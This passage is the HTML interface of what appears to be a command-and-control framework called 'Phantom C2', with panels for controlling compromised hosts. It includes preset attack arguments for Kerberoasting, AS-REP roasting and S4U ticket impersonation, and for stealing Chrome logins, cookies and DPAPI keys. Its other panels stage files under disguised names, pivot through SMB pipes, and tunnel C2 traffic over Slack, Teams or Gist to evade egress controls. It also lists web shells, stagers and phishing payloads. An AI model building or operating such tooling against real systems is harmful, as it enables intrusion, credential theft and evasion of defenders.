    <span class="top-label" id="engagement-timer" title="Engagement duration">⏱ 00:00:00</span>
    <button onclick="toggleNotifications()" style="background:none;border:none;cursor:pointer;font-size:16px;position:relative" id="notif-btn" title="Toggle browser notifications">🔔</button>
    <button onclick="generateReport()" style="background:none;border:none;cursor:pointer;font-size:14px;color:var(--text-muted)" title="Generate report">📄 Report</button>
    <button onclick="exportData()" style="background:none;border:none;cursor:pointer;font-size:14px;color:var(--text-muted)" title="Export JSON">📥 Export</button>
    <button onclick="configureWebhook()" style="background:none;border:none;cursor:pointer;font-size:14px;color:var(--text-muted)" title="Configure webhook">🔗</button>
    <div class="pulse"></div>
    <span class="top-label">Online</span>
    <a href="/logout" style="background:none;border:none;cursor:pointer;font-size:13px;color:var(--red);text-decoration:none;margin-left:8px" title="Logout">⏻ Logout</a>
  </div>
</div>

<div class="app">
  <!-- SIDEBAR ICONS -->
  <div class="sidebar">
    <button class="sidebar-btn active" onclick="nav('dashboard')" title="Dashboard">📊<span class="sb-label">Dashboard</span></button>
    <button class="sidebar-btn" onclick="nav('agents')" title="Agents">
      🖥️<span class="sb-label">Agents</span><span class="badge-count" id="sb-agents" style="display:none">0</span>
    </button>
    <button class="sidebar-btn" onclick="nav('listeners')" title="Listeners">📡<span class="sb-label">Listeners</span></button>
    <button class="sidebar-btn" onclick="nav('tasks')" title="Tasks">📋<span class="sb-label">Tasks</span></button>
    <div class="sidebar-divider"></div>
    <button class="sidebar-btn" onclick="nav('terminal')" title="Terminal">💻<span class="sb-label">Terminal</span></button>
    <button class="sidebar-btn" onclick="nav('payloads')" title="Payloads">🔧<span class="sb-label">Payloads</span></button>
    <button class="sidebar-btn" onclick="nav('files')" title="Files">📂<span class="sb-label">Files</span></button>
    <button class="sidebar-btn" onclick="nav('creds')" title="Credentials">🔑<span class="sb-label">Creds</span></button>
    <button class="sidebar-btn" onclick="nav('loot')" title="Loot">🎯<span class="sb-label">Loot</span></button>
    <button class="sidebar-btn" onclick="nav('pivotgraph')" title="Pivot Map">🗺️<span class="sb-label">Pivot Map</span></button>
    <button class="sidebar-btn" onclick="nav('ioc')" title="IOC Tracker">🚨<span class="sb-label">IOC</span></button>
    <div class="sidebar-divider"></div>
    <button class="sidebar-btn" onclick="nav('templates')" title="Command Templates">📑<span class="sb-label">Templates</span></button>
    <button class="sidebar-btn" onclick="nav('audit')" title="Audit Log">📝<span class="sb-label">Audit</span></button>
    <button class="sidebar-btn" onclick="nav('events')" title="Events">📜<span class="sb-label">Events</span></button>
    <button class="sidebar-btn" id="nav-users" onclick="nav('users')" title="Users">👥<span class="sb-label">Users</span></button>
    <button class="sidebar-btn" onclick="nav('settings')" title="Settings">⚙️<span class="sb-label">Settings</span></button>
    <button class="sidebar-btn" onclick="nav('diagnostics')" title="Diagnostics">🩺<span class="sb-label">Diagnostics</span></button>
    <button class="sidebar-btn" onclick="nav('redirector')" title="Redirector">🔄<span class="sb-label">Redirector</span></button>
    <div class="sidebar-divider"></div>
    <button class="sidebar-btn" onclick="nav('docs')" title="Documentation">📖<span class="sb-label">Docs</span></button>
    <div style="flex:1"></div>
    <button class="sidebar-btn" onclick="toggleTheme()" title="Toggle Theme" id="theme-btn">🌙<span class="sb-label">Theme</span></button>
    <button class="sidebar-btn" onclick="cycleFx()" title="Cycle background FX" id="fx-btn">🌌<span class="sb-label">FX</span></button>
  </div>

  <div class="content">

    <!-- ══════ DASHBOARD ══════ -->
    <div id="p-dashboard" class="page active">
      <div class="stats-grid">
        <div class="stat-card green"><div class="stat-label">Active Agents</div><div class="stat-value green" id="s-agents">0</div><div class="stat-sub" id="s-agents-sub">No agents connected</div></div>
        <div class="stat-card purple"><div class="stat-label">Listeners</div><div class="stat-value purple" id="s-listeners">0</div><div class="stat-sub" id="s-listeners-sub">—</div></div>
        <div class="stat-card blue"><div class="stat-label">Tasks Completed</div><div class="stat-value blue" id="s-tasks">0</div><div class="stat-sub" id="s-tasks-sub">—</div></div>
        <div class="stat-card yellow"><div class="stat-label">Events</div><div class="stat-value yellow" id="s-events">0</div><div class="stat-sub" id="s-events-sub">—</div></div>
      </div>

      <!-- Beacon Graphs Row -->
      <div style="display:grid; grid-template-columns:2fr 1fr 1fr; gap:14px; margin-bottom:16px;">
        <!-- Beacon Timeline Graph -->
        <div class="card">
          <div class="card-header"><h3><span>📈</span> Beacon Activity</h3><span style="font-size:11px;color:var(--text-muted)">Last 60 minutes</span></div>
          <div class="card-body" style="padding:16px;">
            <canvas id="beacon-chart" height="140"></canvas>
          </div>
        </div>
        <!-- OS Distribution -->
        <div class="card">
          <div class="card-header"><h3><span>🎯</span> Targets by OS</h3></div>
          <div class="card-body" style="padding:20px;">
            <canvas id="os-chart" height="150"></canvas>
          </div>
        </div>
        <!-- Session Status -->
        <div class="card">
          <div class="card-header"><h3><span>⚡</span> Session Health</h3></div>
          <div class="card-body" style="padding:20px;" id="session-health">
            <div class="empty" style="padding:20px"><div class="empty-icon" style="font-size:28px">📊</div><div class="empty-sub">No sessions yet</div></div>
          </div>
        </div>
      </div>

      <!-- Network Topology (Cobalt Strike graph view) -->
      <div class="card">
        <div class="card-header"><h3><span>🌐</span> Network Graph</h3><span style="font-size:11px;color:var(--text-muted)">Beacon topology</span></div>
        <div class="card-body" style="padding:0; background:#080c16;">
          <canvas id="network-graph" height="320" style="width:100%;cursor:default;"></canvas>
        </div>
      </div>

      <div style="height:14px"></div>

      <div class="card">
        <div class="card-header"><h3><span>🖥️</span> Connected Agents</h3></div>
        <div class="card-body" id="dash-agents-wrap">
          <div class="empty"><div class="empty-icon">📡</div><div class="empty-text">Waiting for agents...</div><div class="empty-sub">Deploy an agent to get started</div></div>
        </div>
      </div>

      <div class="card">
        <div class="card-header"><h3><span>📋</span> Recent Activity</h3></div>
        <div class="card-body"><table><thead><tr><th>Agent</th><th>Type</th><th>Command</th><th>Status</th><th>Time</th></tr></thead><tbody id="dash-tasks"></tbody></table></div>
      </div>
    </div>

    <!-- ══════ AGENTS ══════ -->
    <div id="p-agents" class="page">
      <div class="card">
        <div class="card-header" style="display:flex;justify-content:space-between;align-items:center">
          <h3><span>🖥️</span> All Agents</h3>
          <div style="display:flex;gap:6px">
            <button class="qbtn" onclick="bulkSelectAll()" style="font-size:11px">Select All</button>
            <input id="bulk-cmd" placeholder="Command for selected agents..." style="padding:5px 10px;background:var(--bg-input);border:1px solid var(--border);border-radius:var(--radius);color:var(--text-primary);font-size:12px;width:250px">
            <button class="qbtn" onclick="bulkSendCmd()" style="font-size:11px;background:var(--accent-glow);color:var(--accent-light)">Run on Selected</button>
            <button class="qbtn" onclick="bulkRemoveDead()" style="font-size:11px;color:var(--red)">Remove Dead</button>
          </div>
        </div>
        <div class="card-body"><table>
          <thead><tr><th style="width:30px"><input type="checkbox" id="bulk-all" onchange="bulkToggleAll(this)"></th><th>Name</th><th>OS</th><th>Hostname</th><th>User</th><th>IP</th><th>Sleep</th><th>Last Seen</th><th>Status</th><th></th></tr></thead>
          <tbody id="all-agents"></tbody>
        </table></div>
      </div>
    </div>

    <!-- ══════ LISTENERS ══════ -->
    <div id="p-listeners" class="page">
      <div style="display:grid;grid-template-columns:1fr 1fr;gap:14px;margin-bottom:16px;">

        <!-- Active Listeners -->
        <div class="card">
          <div class="card-header"><h3><span>📡</span> Active Listeners</h3></div>
          <div class="card-body"><table>
            <thead><tr><th>Name</th><th>Type</th><th>Bind Address</th><th>Status</th><th>Actions</th></tr></thead>
            <tbody id="all-listeners"></tbody>
          </table></div>
        </div>

        <!-- Saved Presets -->
        <div class="card">
          <div class="card-header"><h3><span>💾</span> Saved Presets</h3></div>
          <div class="card-body">
            <div id="presets-list" style="margin-bottom:12px;"></div>
          </div>
        </div>
      </div>

      <!-- Create / Save New Listener -->
      <div class="card">
        <div class="card-header"><h3><span>➕</span> Create Listener</h3></div>
        <div class="card-body padded">
          <div style="display:grid;grid-template-columns:1fr 1fr 2fr 1fr;gap:10px;align-items:end;">
            <div>
              <label style="display:block;font-size:11px;color:var(--text-muted);text-transform:uppercase;letter-spacing:1px;margin-bottom:4px;">Name</label>
              <input type="text" id="ln-name" placeholder="my-listener" style="width:100%;padding:8px 10px;background:var(--bg-input);border:1px solid var(--border);border-radius:var(--radius);color:var(--text-primary);font-size:13px;">
            </div>
            <div>
              <label style="display:block;font-size:11px;color:var(--text-muted);text-transform:uppercase;letter-spacing:1px;margin-bottom:4px;">Type</label>
              <select id="ln-type" style="width:100%;padding:8px 10px;background:var(--bg-input);border:1px solid var(--border);border-radius:var(--radius);color:var(--text-primary);font-size:13px;" onchange="onListenerTypeChange()">
                <option value="http">HTTP</option>
                <option value="https">HTTPS</option>
                <option value="ws">WebSocket (ws://)</option>
                <option value="wss">WebSocket TLS (wss://)</option>
                <option value="tcp">TCP (Raw)</option>
                <option value="dns">DNS</option>
                <option value="smb">SMB (Named Pipe)</option>
              </select>
            </div>
            <div id="ln-bind-wrap">
              <label style="display:block;font-size:11px;color:var(--text-muted);text-transform:uppercase;letter-spacing:1px;margin-bottom:4px;">Bind Address</label>
              <input type="text" id="ln-bind" placeholder="0.0.0.0:8080" style="width:100%;padding:8px 10px;background:var(--bg-input);border:1px solid var(--border);border-radius:var(--radius);color:var(--text-primary);font-size:13px;font-family:monospace;">
            </div>
            <div id="ln-profile-wrap">
              <label style="display:block;font-size:11px;color:var(--text-muted);text-transform:uppercase;letter-spacing:1px;margin-bottom:4px;">Profile</label>
              <select id="ln-profile" style="width:100%;padding:8px 10px;background:var(--bg-input);border:1px solid var(--border);border-radius:var(--radius);color:var(--text-primary);font-size:13px;">
                <option value="default">Default</option>
                <option value="microsoft">Microsoft 365</option>
                <option value="cloudflare">Cloudflare</option>
              </select>
            </div>
          </div>
          <!-- SMB note (hidden unless SMB selected) -->
          <div id="ln-smb-note" style="display:none;margin-top:10px;padding:10px 14px;background:var(--bg-input);border:1px solid var(--border);border-radius:var(--radius);font-size:12px;color:var(--text-muted)">
            <span style="color:var(--cyan);font-weight:600">🔗 SMB Named Pipe is agent-side</span> — the pipe relay runs on a compromised host, not the C2 server.<br>
            To start a relay: go to <strong>Terminal</strong>, select an agent, and use the <strong>SMB Pivot</strong> card (or type <code style="color:var(--cyan)">pivot start</code>).
          </div>
          <div style="display:flex;gap:8px;margin-top:12px;">
            <button class="btn" onclick="createListener(false)" style="padding:8px 18px;font-size:13px;">🚀 Create & Start</button>
            <button class="btn" onclick="createListener(true)" style="padding:8px 18px;font-size:13px;background:var(--green);">💾 Create, Start & Save Preset</button>
            <button class="qbtn" onclick="savePresetOnly()" style="padding:8px 14px;font-size:12px;">💾 Save as Preset Only</button>
          </div>
        </div>
      </div>
    </div>

    <!-- ══════ TASKS ══════ -->
    <div id="p-tasks" class="page">
      <div class="card">
        <div class="card-header"><h3><span>📋</span> Task History</h3></div>
        <div class="card-body"><table>
          <thead><tr><th>ID</th><th>Agent</th><th>Type</th><th>Command</th><th>Status</th><th>Time</th><th style="max-width:300px">Output</th></tr></thead>
          <tbody id="all-tasks"></tbody>
        </table></div>
      </div>
    </div>

    <!-- ══════ TERMINAL ══════ -->
    <div id="p-terminal" class="page">
      <!-- Agent session tabs -->
      <div id="agent-tabs" style="display:flex;gap:4px;margin-bottom:10px;flex-wrap:wrap;border-bottom:1px solid var(--border);padding-bottom:8px">
        <span style="color:var(--text-muted);font-size:11px;padding:6px 0;margin-right:6px">SESSIONS:</span>
      </div>

      <div style="display:flex; gap:12px; align-items:center; margin-bottom:14px;">
        <span style="color:var(--text-muted); font-size:12px; font-weight:600; text-transform:uppercase; letter-spacing:1px;">Target</span>
        <div class="select-wrap">
          <select id="agent-select">
            <option value="">Select an agent...</option>
          </select>
        </div>
        <span id="agent-badge-area"></span>
        <div style="margin-left:auto;display:flex;gap:8px;align-items:center">
          <input type="number" id="agent-sleep" placeholder="Sleep" style="width:60px;padding:5px 8px;background:var(--bg-input);border:1px solid var(--border);border-radius:var(--radius);color:var(--text-primary);font-size:12px" title="Sleep seconds">
          <input type="number" id="agent-jitter" placeholder="Jitter" style="width:60px;padding:5px 8px;background:var(--bg-input);border:1px solid var(--border);border-radius:var(--radius);color:var(--text-primary);font-size:12px" title="Jitter %">
          <button class="qbtn" onclick="updateSleep()" style="font-size:11px;padding:5px 10px" title="Update agent sleep/jitter">Set Sleep</button>
          <button class="qbtn" onclick="setKillDate()" style="font-size:11px;padding:5px 10px;color:var(--red)" title="Set agent kill date">Kill Date</button>
        </div>
      </div>

      <div class="terminal">
        <div class="term-bar">
          <div class="term-dot r"></div><div class="term-dot y"></div><div class="term-dot g"></div>
          <span class="term-title" id="term-title">Phantom C2 — Select an agent to begin</span>
        </div>
        <div class="term-body" id="term-body">
          <div class="term-hero">
            <div class="term-hero-title">PHANTOM&nbsp;C2</div>
            <div class="term-hero-sub">Interactive Terminal</div>
            <div class="term-hero-rule"></div>
          </div>
          <div style="margin-top:10px;text-align:center"><span class="term-dim">→ </span><span class="term-output">Select an agent above, then type </span><span class="term-info">help</span><span class="term-output"> for all commands.</span></div>
          <div>&nbsp;</div>
        </div>
        <div class="term-input-row">
          <span class="term-prompt" id="term-prompt">phantom &gt;</span>
          <input class="term-input" id="term-input" placeholder="Type a command..." onkeydown="if(event.key==='Enter')sendTermCmd()" autofocus>
        </div>
      </div>

      <!-- .NET Assembly + Upload + Pivot -->
      <div style="display:grid;grid-template-columns:1fr 1fr 1fr;gap:14px;margin-top:14px">

        <!-- .NET Assembly -->
        <div class="card" style="border-top:2px solid rgba(234,179,8,0.5)">
          <div class="card-header" style="display:flex;align-items:center;justify-content:space-between">
            <h3 style="margin:0;display:flex;align-items:center;gap:8px"><span>⚡</span> .NET Assembly</h3>
            <span style="font-size:10px;font-weight:700;padding:2px 8px;border-radius:10px;background:rgba(234,179,8,0.12);color:#ca8a04;border:1px solid rgba(234,179,8,0.3)">IN-MEMORY</span>
          </div>
          <div class="card-body padded">
            <!-- File + path -->
            <div style="margin-bottom:10px">
              <label style="display:block;font-size:10px;color:var(--text-muted);text-transform:uppercase;letter-spacing:1px;margin-bottom:4px">Assembly File (.exe / .dll)</label>
              <input type="file" id="term-asm-file" accept=".exe,.dll" style="width:100%;padding:7px 10px;background:var(--bg-input);border:1px solid var(--border);border-radius:var(--radius);color:var(--text-primary);font-size:12px;box-sizing:border-box">
            </div>
            <div style="margin-bottom:10px">
              <label style="display:block;font-size:10px;color:var(--text-muted);text-transform:uppercase;letter-spacing:1px;margin-bottom:4px">Stage Path (remote)</label>
              <input id="term-asm-path" placeholder="C:\Windows\Temp\" style="width:100%;padding:7px 10px;background:var(--bg-input);border:1px solid var(--border);border-radius:var(--radius);color:var(--text-primary);font-size:12px;font-family:monospace;box-sizing:border-box">
            </div>
            <!-- Tool tabs -->
            <div style="margin-bottom:8px">
              <label style="display:block;font-size:10px;color:var(--text-muted);text-transform:uppercase;letter-spacing:1px;margin-bottom:6px">Quick Args</label>
              <div style="display:flex;gap:4px;margin-bottom:8px;flex-wrap:wrap">
                <button onclick="asmTab('seatbelt')" id="asmt-seatbelt" style="padding:4px 10px;font-size:11px;border-radius:4px;border:1px solid rgba(234,179,8,0.5);background:rgba(234,179,8,0.15);color:#ca8a04;cursor:pointer;font-weight:600">Seatbelt</button>
                <button onclick="asmTab('rubeus')" id="asmt-rubeus" style="padding:4px 10px;font-size:11px;border-radius:4px;border:1px solid var(--border);background:var(--bg-input);color:var(--text-muted);cursor:pointer">Rubeus</button>
                <button onclick="asmTab('sharphound')" id="asmt-sharphound" style="padding:4px 10px;font-size:11px;border-radius:4px;border:1px solid var(--border);background:var(--bg-input);color:var(--text-muted);cursor:pointer">SharpHound</button>
                <button onclick="asmTab('misc')" id="asmt-misc" style="padding:4px 10px;font-size:11px;border-radius:4px;border:1px solid var(--border);background:var(--bg-input);color:var(--text-muted);cursor:pointer">Other</button>
              </div>
              <div id="asmq-seatbelt" style="display:flex;flex-wrap:wrap;gap:4px">
                <button class="qbtn" onclick="setAsmArg('-group=all')">-group=all</button>
                <button class="qbtn" onclick="setAsmArg('-group=user')">-group=user</button>
                <button class="qbtn" onclick="setAsmArg('-group=system')">-group=system</button>
                <button class="qbtn" onclick="setAsmArg('-group=misc')">-group=misc</button>
                <button class="qbtn" onclick="setAsmArg('CredEnum')">CredEnum</button>
                <button class="qbtn" onclick="setAsmArg('DotNet')">DotNet</button>
              </div>
              <div id="asmq-rubeus" style="display:none;flex-wrap:wrap;gap:4px">
                <button class="qbtn" onclick="setAsmArg('kerberoast')">kerberoast</button>
                <button class="qbtn" onclick="setAsmArg('asreproast')">asreproast</button>
                <button class="qbtn" onclick="setAsmArg('triage')">triage</button>
                <button class="qbtn" onclick="setAsmArg('klist')">klist</button>
                <button class="qbtn" onclick="setAsmArg('dump')">dump</button>
                <button class="qbtn" onclick="setAsmArg('monitor /interval:5')">monitor</button>
                <button class="qbtn" onclick="setAsmArg('hash /password:Password123!')">hash</button>
                <button class="qbtn" onclick="setAsmArg('s4u /user:USER /rc4:HASH /impersonateuser:administrator /msdsspn:cifs/TARGET /ptt')">s4u /ptt</button>
              </div>
              <div id="asmq-sharphound" style="display:none;flex-wrap:wrap;gap:4px">
                <button class="qbtn" onclick="setAsmArg('-c All')">-c All</button>
                <button class="qbtn" onclick="setAsmArg('-c DCOnly')">DCOnly</button>
                <button class="qbtn" onclick="setAsmArg('find /vulnerable')">Certify vuln</button>
                <button class="qbtn" onclick="setAsmArg('cas')">Certify cas</button>
                <button class="qbtn" onclick="setAsmArg('audit')">SharpUp audit</button>
                <button class="qbtn" onclick="setAsmArg('all')">SharpUp all</button>
              </div>
              <div id="asmq-misc" style="display:none;flex-wrap:wrap;gap:4px">
                <button class="qbtn" onclick="setAsmArg('triage')">DPAPI triage</button>
                <button class="qbtn" onclick="setAsmArg('masterkeys')">DPAPI masterkeys</button>
                <button class="qbtn" onclick="setAsmArg('logins')">Chrome logins</button>
                <button class="qbtn" onclick="setAsmArg('cookies')">Chrome cookies</button>
                <button class="qbtn" onclick="setAsmArg('Get-DomainUser')">Get-DomainUser</button>
                <button class="qbtn" onclick="setAsmArg('Get-DomainComputer')">Get-DomainComputer</button>
                <button class="qbtn" onclick="setAsmArg('Find-DomainShare')">Find-DomainShare</button>
              </div>
            </div>
            <!-- Args + run -->
            <div style="display:flex;gap:6px;margin-top:10px;align-items:center">
              <input id="term-asm-args" placeholder="Arguments..." style="flex:1;padding:8px 10px;background:var(--bg-input);border:1px solid var(--border);border-radius:var(--radius);color:var(--text-primary);font-size:12px;font-family:monospace">
              <button onclick="termExecuteAssembly()" style="padding:8px 16px;font-size:12px;font-weight:700;background:linear-gradient(135deg,rgba(234,179,8,0.7),rgba(245,158,11,0.7));border:none;border-radius:var(--radius);color:#fff;cursor:pointer;white-space:nowrap">⚡ Run</button>
            </div>
          </div>
        </div>

        <!-- Upload File to Agent -->
        <div class="card" style="border-top:2px solid rgba(99,102,241,0.5)">
          <div class="card-header" style="display:flex;align-items:center;justify-content:space-between">
            <h3 style="margin:0;display:flex;align-items:center;gap:8px"><span>📤</span> Upload to Agent</h3>
            <span id="upload-status-badge" style="font-size:10px;font-weight:700;padding:2px 8px;border-radius:10px;background:rgba(99,102,241,0.12);color:var(--purple);border:1px solid rgba(99,102,241,0.3)">READY</span>
          </div>
          <div class="card-body padded">
            <!-- Drop zone -->
            <div id="upload-dropzone" onclick="document.getElementById('term-upload-file').click()" ondragover="event.preventDefault();this.style.borderColor='var(--purple)'" ondragleave="this.style.borderColor='var(--border)'" ondrop="uploadDropHandler(event)" style="border:2px dashed var(--border);border-radius:8px;padding:20px;text-align:center;cursor:pointer;margin-bottom:12px;transition:border-color .2s">
              <div style="font-size:24px;margin-bottom:6px">📁</div>
              <div id="upload-drop-label" style="font-size:12px;color:var(--text-muted)">Drop file here or <span style="color:var(--purple)">click to browse</span></div>
              <input type="file" id="term-upload-file" onchange="uploadFileSelected()" style="display:none">
            </div>
            <!-- Remote path -->
            <div style="margin-bottom:10px">
              <label style="display:block;font-size:10px;color:var(--text-muted);text-transform:uppercase;letter-spacing:1px;margin-bottom:4px">Remote Destination</label>
              <input id="term-upload-path" placeholder="C:\Users\Public\update.exe" style="width:100%;padding:8px 10px;background:var(--bg-input);border:1px solid var(--border);border-radius:var(--radius);color:var(--text-primary);font-size:12px;font-family:monospace;box-sizing:border-box">
            </div>
            <!-- Quick paths -->
            <div style="margin-bottom:12px">
              <label style="display:block;font-size:10px;color:var(--text-muted);text-transform:uppercase;letter-spacing:1px;margin-bottom:5px">Quick Paths</label>
              <div style="display:flex;flex-wrap:wrap;gap:4px">
                <button class="qbtn" onclick="setUploadPath('C:\\Windows\\Temp\\')">%TEMP%</button>
                <button class="qbtn" onclick="setUploadPath('C:\\Users\\Public\\')">Public</button>
                <button class="qbtn" onclick="setUploadPath('C:\\ProgramData\\')">ProgramData</button>
                <button class="qbtn" onclick="setUploadPath('/tmp/')">/tmp</button>
                <button class="qbtn" onclick="setUploadPath('/dev/shm/')">/dev/shm</button>
              </div>
            </div>
            <button onclick="termUploadFile()" style="width:100%;padding:10px;font-size:13px;font-weight:700;background:linear-gradient(135deg,rgba(99,102,241,0.8),rgba(139,92,246,0.8));border:none;border-radius:var(--radius);color:#fff;cursor:pointer">
              📤 &nbsp;Upload File
            </button>
            <div id="upload-result" style="margin-top:10px;font-size:12px;font-family:monospace"></div>
          </div>
        </div>

        <!-- Pivot Control -->
        <div class="card" style="border-top:2px solid rgba(34,197,94,0.5)">
          <div class="card-header" style="display:flex;align-items:center;justify-content:space-between">
            <h3 style="margin:0;display:flex;align-items:center;gap:8px"><span>🔗</span> Pivot Control</h3>
            <span id="pivot-status-badge" style="font-size:10px;font-weight:700;padding:2px 8px;border-radius:10px;background:rgba(100,100,100,0.12);color:var(--text-muted);border:1px solid var(--border)">IDLE</span>
          </div>
          <div class="card-body padded">
            <!-- Mode tabs -->
            <div style="display:flex;gap:0;margin-bottom:14px;border:1px solid var(--border);border-radius:6px;overflow:hidden">
              <button id="pivot-tab-smb" onclick="pivotTab('smb')" style="flex:1;padding:8px;font-size:12px;font-weight:600;border:none;cursor:pointer;background:rgba(34,197,94,0.15);color:#16a34a;border-right:1px solid var(--border)">🪟 SMB Pipe</button>
              <button id="pivot-tab-tcp" onclick="pivotTab('tcp')" style="flex:1;padding:8px;font-size:12px;font-weight:600;border:none;cursor:pointer;background:var(--bg-input);color:var(--text-muted)">🌐 TCP Relay</button>
            </div>

            <!-- SMB panel -->
            <div id="pivot-panel-smb">
              <div style="padding:8px 10px;background:rgba(34,197,94,0.06);border:1px solid rgba(34,197,94,0.2);border-radius:6px;font-size:11px;color:var(--text-muted);margin-bottom:12px">
                Internal agents connect via <span style="color:var(--cyan);font-family:monospace">\\host\pipe\&lt;name&gt;</span> — Windows only
              </div>
              <div style="margin-bottom:10px">
                <label style="display:block;font-size:10px;color:var(--text-muted);text-transform:uppercase;letter-spacing:1px;margin-bottom:4px">Pipe Name</label>
                <input id="pivot-pipe-name" value="msupdate" style="width:100%;padding:8px 10px;background:var(--bg-input);border:1px solid var(--border);border-radius:var(--radius);color:var(--text-primary);font-size:12px;font-family:monospace;box-sizing:border-box">
              </div>
              <div style="display:flex;gap:6px">
                <button onclick="sendPivotCmd('start')" style="flex:1;padding:8px;font-size:12px;font-weight:600;background:rgba(34,197,94,0.15);border:1px solid rgba(34,197,94,0.4);border-radius:var(--radius);color:#16a34a;cursor:pointer">▶ Start</button>
                <button onclick="sendPivotCmd('stop')" style="flex:1;padding:8px;font-size:12px;font-weight:600;background:rgba(239,68,68,0.1);border:1px solid rgba(239,68,68,0.3);border-radius:var(--radius);color:#ef4444;cursor:pointer">■ Stop</button>
                <button onclick="sendPivotCmd('list')" class="qbtn" style="flex:1;padding:8px;font-size:12px">≡ List</button>
              </div>
            </div>

            <!-- TCP panel -->
            <div id="pivot-panel-tcp" style="display:none">
              <div style="padding:8px 10px;background:rgba(99,102,241,0.06);border:1px solid rgba(99,102,241,0.2);border-radius:6px;font-size:11px;color:var(--text-muted);margin-bottom:12px">
                Binds a TCP port on the agent — works on Linux and Windows
              </div>
              <div style="margin-bottom:10px">
                <label style="display:block;font-size:10px;color:var(--text-muted);text-transform:uppercase;letter-spacing:1px;margin-bottom:4px">Bind Address (port or host:port)</label>
                <input id="pivot-tcp-addr" value="4444" style="width:100%;padding:8px 10px;background:var(--bg-input);border:1px solid var(--border);border-radius:var(--radius);color:var(--text-primary);font-size:12px;font-family:monospace;box-sizing:border-box">
              </div>
              <div style="display:flex;gap:6px">
                <button onclick="sendTCPPivotCmd('tcp-start')" style="flex:1;padding:8px;font-size:12px;font-weight:600;background:rgba(34,197,94,0.15);border:1px solid rgba(34,197,94,0.4);border-radius:var(--radius);color:#16a34a;cursor:pointer">▶ Start</button>
                <button onclick="sendTCPPivotCmd('tcp-stop')" style="flex:1;padding:8px;font-size:12px;font-weight:600;background:rgba(239,68,68,0.1);border:1px solid rgba(239,68,68,0.3);border-radius:var(--radius);color:#ef4444;cursor:pointer">■ Stop</button>
                <button onclick="sendTCPPivotCmd('tcp-list')" class="qbtn" style="flex:1;padding:8px;font-size:12px">≡ List</button>
              </div>
            </div>

            <div id="pivot-result" style="margin-top:12px;font-size:12px;font-family:monospace;color:var(--green);white-space:pre-wrap;min-height:24px;padding:6px 0"></div>
          </div>
        </div>

        <!-- ExC2 Channels -->
        <div class="card" style="border-top:2px solid rgba(56,189,248,0.5)">
          <div class="card-header" style="display:flex;align-items:center;justify-content:space-between">
            <h3 style="margin:0;display:flex;align-items:center;gap:8px"><span>📡</span> ExC2 Channels</h3>
            <span id="exchannel-status-badge" style="font-size:10px;font-weight:700;padding:2px 8px;border-radius:10px;background:rgba(100,100,100,0.12);color:var(--text-muted);border:1px solid var(--border)">INACTIVE</span>
          </div>
          <div class="card-body padded">
            <p style="font-size:12px;color:var(--text-muted);margin-bottom:12px">Route C2 traffic through SaaS platforms to bypass egress controls.</p>

            <!-- Channel selector cards -->
            <div style="display:grid;grid-template-columns:1fr 1fr 1fr;gap:6px;margin-bottom:14px">
              <label id="exc-card-slack" onclick="selectExChannel('slack')" style="display:flex;flex-direction:column;align-items:center;gap:4px;padding:10px 6px;border:2px solid rgba(56,189,248,0.5);border-radius:8px;cursor:pointer;background:rgba(56,189,248,0.08);text-align:center">
                <span style="font-size:20px">💬</span>
                <span style="font-size:11px;font-weight:600;color:#0ea5e9">Slack</span>
                <input type="radio" name="exchannel-radio" value="slack" checked style="display:none">
              </label>
              <label id="exc-card-teams" onclick="selectExChannel('teams')" style="display:flex;flex-direction:column;align-items:center;gap:4px;padding:10px 6px;border:1px solid var(--border);border-radius:8px;cursor:pointer;background:var(--bg-input);text-align:center">
                <span style="font-size:20px">🟦</span>
                <span style="font-size:11px;font-weight:600;color:var(--text-muted)">Teams</span>
                <input type="radio" name="exchannel-radio" value="teams" style="display:none">
              </label>
              <label id="exc-card-gist" onclick="selectExChannel('gist')" style="display:flex;flex-direction:column;align-items:center;gap:4px;padding:10px 6px;border:1px solid var(--border);border-radius:8px;cursor:pointer;background:var(--bg-input);text-align:center">
                <span style="font-size:20px">🐙</span>
                <span style="font-size:11px;font-weight:600;color:var(--text-muted)">Gist</span>
                <input type="radio" name="exchannel-radio" value="gist" style="display:none">
              </label>
            </div>

            <!-- Hidden select kept for JS compatibility -->
            <select id="exchannel-name" style="display:none">
              <option value="slack">Slack</option>
              <option value="teams">Microsoft Teams</option>
              <option value="gist">GitHub Gist</option>
            </select>

            <!-- Token field -->
            <div style="margin-bottom:14px">
              <label style="display:block;font-size:10px;color:var(--text-muted);text-transform:uppercase;letter-spacing:1px;margin-bottom:4px">API Token / Webhook</label>
              <input id="exchannel-token" type="password" placeholder="xoxb-... or webhook URL" style="width:100%;padding:8px 10px;background:var(--bg-input);border:1px solid var(--border);border-radius:var(--radius);color:var(--text-primary);font-size:12px;font-family:monospace;box-sizing:border-box">
            </div>

            <!-- Controls -->
            <div style="display:flex;gap:6px;margin-bottom:12px">
              <button onclick="sendExChannelCmd('start')" style="flex:1;padding:9px;font-size:12px;font-weight:600;background:rgba(34,197,94,0.15);border:1px solid rgba(34,197,94,0.4);border-radius:var(--radius);color:#16a34a;cursor:pointer">▶ Start</button>
              <button onclick="sendExChannelCmd('stop')" style="flex:1;padding:9px;font-size:12px;font-weight:600;background:rgba(239,68,68,0.1);border:1px solid rgba(239,68,68,0.3);border-radius:var(--radius);color:#ef4444;cursor:pointer">■ Stop</button>
              <button onclick="loadExChannels()" class="qbtn" style="flex:1;padding:9px;font-size:12px">≡ List</button>
            </div>

            <div id="exchannel-result" style="font-size:12px;font-family:monospace;color:var(--green);white-space:pre-wrap;min-height:24px"></div>
          </div>
        </div>
      </div>
    </div>

    <!-- ══════ PAYLOADS ══════ -->
    <div id="p-payloads" class="page">

      <!-- Stats bar -->
      <div class="stats-grid" style="grid-template-columns:repeat(5,1fr);margin-bottom:20px">
        <div class="stat-card purple"><div class="stat-label">Agent Binaries</div><div class="stat-value purple" style="font-size:26px">6</div><div class="stat-sub">Win · Linux · macOS · DLL</div></div>
        <div class="stat-card blue"><div class="stat-label">Web Shells</div><div class="stat-value blue" style="font-size:26px">3</div><div class="stat-sub">ASPX · PHP · JSP</div></div>
        <div class="stat-card green"><div class="stat-label">Stagers</div><div class="stat-value green" style="font-size:26px">3</div><div class="stat-sub">PS · Bash · Python</div></div>
        <div class="stat-card yellow"><div class="stat-label">Phishing</div><div class="stat-value yellow" style="font-size:26px">2</div><div class="stat-sub">HTA · VBA Macro</div></div>
        <div class="stat-card purple"><div class="stat-label">Mobile</div><div class="stat-value purple" style="font-size:26px">3+</div><div class="stat-sub">APK · iOS · 30 templates</div></div>
      </div>

      <!-- Generator -->
